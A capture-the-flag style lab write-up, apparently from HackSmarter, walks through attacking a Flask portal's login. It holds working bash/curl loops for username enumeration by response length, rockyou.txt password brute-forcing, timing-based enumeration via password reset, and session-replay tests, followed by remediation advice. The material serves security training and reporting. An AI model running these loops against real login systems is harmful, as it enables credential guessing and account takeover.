# HackSmarter – Attacking Authentication Lab (Methodology-First Walkthrough)

This repository documents a full, repeatable workflow for testing authentication + session management weaknesses in a HackSmarter lab. The focus is **signal over noise**: baselines → measurable deltas → controlled automation → evidence.

---

## Scope & Target

- Target: `10.1.160.197`
- Access: OpenVPN (WSL2 Kali)
- Web stack: Werkzeug httpd `3.1.5` (Python `3.12.3`)
- Tools:
  - `nmap`
  - `curl`
  - `wc`, `grep`, bash loops
  - `rockyou.txt`
  - wordlists: `names1.txt`, `names2.txt`

---

## Methodology (Stable Core)

1. VPN verification (`tun0`)
2. Target reachability validation
3. Port/service confirmation (nmap)
4. Baseline behavior measurement (status/length/timing)
5. Controlled enumeration
6. Manual validation
7. Evidence capture
8. Structured documentation

No blind fuzzing. No random exploitation. Signal over noise.

---

# Phase 1 — Network Access + Service Discovery

## 1) Confirm VPN (tun0)
**Why:** Prevent false negatives and scanning the wrong network.

```bash
ip -br a
Observed:
tun0 present (example): 10.200.36.146/16

2) Confirm target reachability
ping -c 2 10.1.160.197

Observed: 0% packet loss

3) Confirm open ports (full TCP)

Why: Auth surfaces may not be on 80/443. Don’t assume.

sudo nmap -n -Pn --reason -p- 10.1.160.197 -oA 01_full_tcp

Output (key):

22/tcp open  ssh
80/tcp open  http
4) Fingerprint services

Why: Framework hints help interpret auth behavior (redirects, cookies, error handling).

sudo nmap -n -Pn -sC -sV -p 22,80 10.1.160.197 -oA 02_service_enum

Output (key):

OpenSSH 9.6p1 Ubuntu

Werkzeug httpd 3.1.5 (Python 3.12.3)

HTTP title: Hack Smarter Portal

Requested resource was /login

Phase 2 — Login Surface Mapping (Before Attacking)
5) Fetch login page + baseline size

Why: Establish baseline before automation.

curl -i -s http://10.1.160.197/login | head -n 20
curl -s http://10.1.160.197/login | wc -c

Observed:

HTTP/1.1 200 OK

Content-Length: 3309

Session cookie set on GET

6) Identify login parameters

Why: Never automate before confirming parameter names.

curl -s http://10.1.160.197/login > 03_login_page.html
grep -i "input" 03_login_page.html

Output (key):

<input name="username" placeholder="Username">
<input name="password" type="password" placeholder="Password">

So POST body format is:

username=<value>&password=<value>

Finding 1 — Username Enumeration (Login)

Definition: App leaks whether a username exists via observable differences (message/length/status).

7) Measure invalid-user baseline (length)
curl -s -X POST http://10.1.160.197/login \
-d "username=notrealuser123&password=test" | wc -c

Observed:

Invalid user length = 3409

8) Measure valid-user (wrong password) length
curl -s -X POST http://10.1.160.197/login \
-d "username=student&password=wrongpass" | wc -c

Observed:

Valid user (wrong pass) length = 3403

✅ Enumeration oracle confirmed:

3409 → invalid user

3403 → valid user

9) Enumerate names1.txt (find valid user)
while read user; do
  len=$(curl -s -X POST http://10.1.160.197/login \
  -d "username=$user&password=test" | wc -c)

  if [ "$len" != "3409" ]; then
    echo "VALID USER FOUND: $user -> $len"
  fi
done < /mnt/c/Users/tmlyz/Downloads/names1.txt

Observed:

VALID USER FOUND: tony -> 3403

✅ Valid user identified: tony

Finding 2 — Password Spraying / Brute Force (Lab)

Goal: Find Tony’s password using a safe, controlled success indicator.

10) Confirm failure behavior
curl -i -s -X POST http://10.1.160.197/login \
-d "username=tony&password=wrongpass" | head -n 10

Observed:

HTTP/1.1 200 OK on failure

11) Brute force Tony using rockyou.txt

Why: Detect success by HTTP status code (302 redirect), not page size.

while read -r pass; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST http://10.1.160.197/login \
    -d "username=tony&password=$pass")

  if [ "$code" = "302" ]; then
    echo "PASSWORD FOUND: $pass"
    break
  fi
done < /usr/share/wordlists/rockyou.txt

Observed:

PASSWORD FOUND: basketball

✅ Credentials (lab): tony : basketball

Finding 3 — User Enumeration via Password Reset (Timing Attack)

Concept: Even if response text is generic, valid users may trigger slower processing (email workflow), revealing existence by timing.

12) Identify reset endpoint from login HTML
grep -i "reset\|forgot\|password" 03_login_page.html

Observed:

/reset-password

13) Confirm reset page and parameter
curl -i -s http://10.1.160.197/reset-password | head -n 12

curl -s http://10.1.160.197/reset-password > 04_reset_page.html
grep -i "input" 04_reset_page.html

Observed:

HTTP/1.1 200 OK

Form says: “Enter your username…”

Input: name="username"

14) Prove timing oracle (invalid vs valid)
for i in {1..5}; do
  curl -s -o /dev/null -w "invalid $i -> %{time_total}\n" \
  -X POST http://10.1.160.197/reset-password \
  -d "username=notrealuser123"
done

for i in {1..5}; do
  curl -s -o /dev/null -w "tony $i -> %{time_total}\n" \
  -X POST http://10.1.160.197/reset-password \
  -d "username=tony"
done

Observed:

Invalid ~ 0.13–0.34s (variable)

Tony ~ 1.58–1.64s (consistent)

✅ Timing oracle confirmed.

15) Enumerate names2.txt by timing

(3 samples/user → average; sort ascending)

NAMES2="/mnt/c/Users/tmlyz/Downloads/names2.txt"

while read -r user; do
  total=0
  for i in 1 2 3; do
    t=$(curl -s -o /dev/null -w "%{time_total}" \
      -X POST http://10.1.160.197/reset-password \
      -d "username=$user")
    total=$(awk -v a="$total" -v b="$t" 'BEGIN{print a+b}')
    sleep 0.05
  done
  avg=$(awk -v s="$total" 'BEGIN{print s/3}')
  printf "%-15s %s\n" "$user" "$avg"
done < "$NAMES2" | sort -k2 -n

Observed outlier (slowest):

johnny 1.61574

✅ Valid user discovered by timing: johnny

Session Management – Improper Session Invalidation (Critical Chain)

We tested whether an old session remains valid after:

password change

email change

logout

16) Login and save session cookie
curl -i -c session.txt -s -X POST http://10.1.160.197/login \
-d "username=tony&password=basketball"

Observed:

HTTP/1.1 302 FOUND + Set-Cookie: session=...

17) Confirm session works (authenticated page)
curl -b session.txt -i http://10.1.160.197/profile | head -n 10

Observed:

HTTP/1.1 200 OK

18) Discover profile action fields
curl -s -b session.txt http://10.1.160.197/profile | grep -i "update_password\|name=\""

Observed (key):

update phone: action=update_info + phone=...

password: action=update_password + new_password=...

email: action=update_email + user_id=1 + email=...

Test A — Session NOT invalidated on password change (Vulnerable)
Baseline: update phone works
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_info&phone=555-0198" | head -n 8

Observed: HTTP/1.1 200 OK

Change password (no current password required)
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_password&new_password=basketball1" | head -n 8

Observed: HTTP/1.1 200 OK

Replay old session update after password change
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_info&phone=555-0101" | head -n 8

Observed: HTTP/1.1 200 OK

✅ Finding: Session persists after password change (improper invalidation)

Test B — Session NOT invalidated on email change (Vulnerable)
Change email
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_email&user_id=1&email=tony2@hacksmarter.local" | head -n 8

Observed: HTTP/1.1 200 OK

Replay old session update after email change
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_info&phone=555-0102" | head -n 8

Observed: HTTP/1.1 200 OK

✅ Finding: Session persists after email change (improper invalidation)

Test C — Session NOT invalidated on logout (Vulnerable)
Logout
curl -i -s -b session.txt http://10.1.160.197/logout | head -n 8

Observed: HTTP/1.1 302 FOUND → /login

Replay old session update after logout
curl -i -s -b session.txt -X POST http://10.1.160.197/profile \
-d "action=update_info&phone=555-0103" | head -n 8

Observed: HTTP/1.1 200 OK

✅ Finding: Logout does not destroy session server-side (improper invalidation)

Finding — Sensitive Changes Without Re-Authentication

Password and email updates do not require:

current password, or

MFA, or

confirmation to old email

This makes session theft far more dangerous:
Session hijack → change password/email → permanent account takeover.

Session Fixation Test (Strength + Improvement Note)
Pre-login cookie vs post-login cookie
curl -i -c prelogin.txt -s http://10.1.160.197/login | head -n 8
curl -i -s -b prelogin.txt -c postlogin.txt -X POST http://10.1.160.197/login \
-d "username=tony&password=basketball" | head -n 8

echo "PRELOGIN:";  grep -o 'session.*' prelogin.txt
echo "POSTLOGIN:"; grep -o 'session.*' postlogin.txt

Observed:

Pre-login cookie payload contains only session_id

Post-login cookie payload includes role + user + session_id

✅ Strength: Session cookie changes materially on login (anonymous → authenticated).
⚠ Improvement: The session_id value appears unchanged across login; best practice is to rotate session identifier on privilege change.

Findings Summary (Report-Style)
Category	Finding	Result
Auth	Username enumeration (login length delta)	✅ Vulnerable
Auth	Password spraying possible	✅ Vulnerable
Auth	Password reset timing enumeration	✅ Vulnerable
Session Mgmt	No invalidation on password change	✅ Vulnerable
Session Mgmt	No invalidation on email change	✅ Vulnerable
Session Mgmt	No invalidation on logout	✅ Vulnerable
Session Mgmt	Session fixation	⚠ Partial mitigation (cookie changes, but session_id not rotated)
Workflow	Sensitive changes require re-auth	❌ Not enforced
Recommendations (High Value)

Return uniform login errors (message/length/status)

Rate limit login/reset/registration

Invalidate all sessions on:

password change

email change

logout

Require re-authentication (current password + MFA) for sensitive changes

Rotate session identifiers on login/privilege changes

Ensure password reset timing is constant (or add equalized delay)

Notes for HackSmarter Community Review

This write-up emphasizes:

safe lab-only automation

measurable evidence

controlled testing

professional reporting mindset

No blind scanning. No random exploitation.

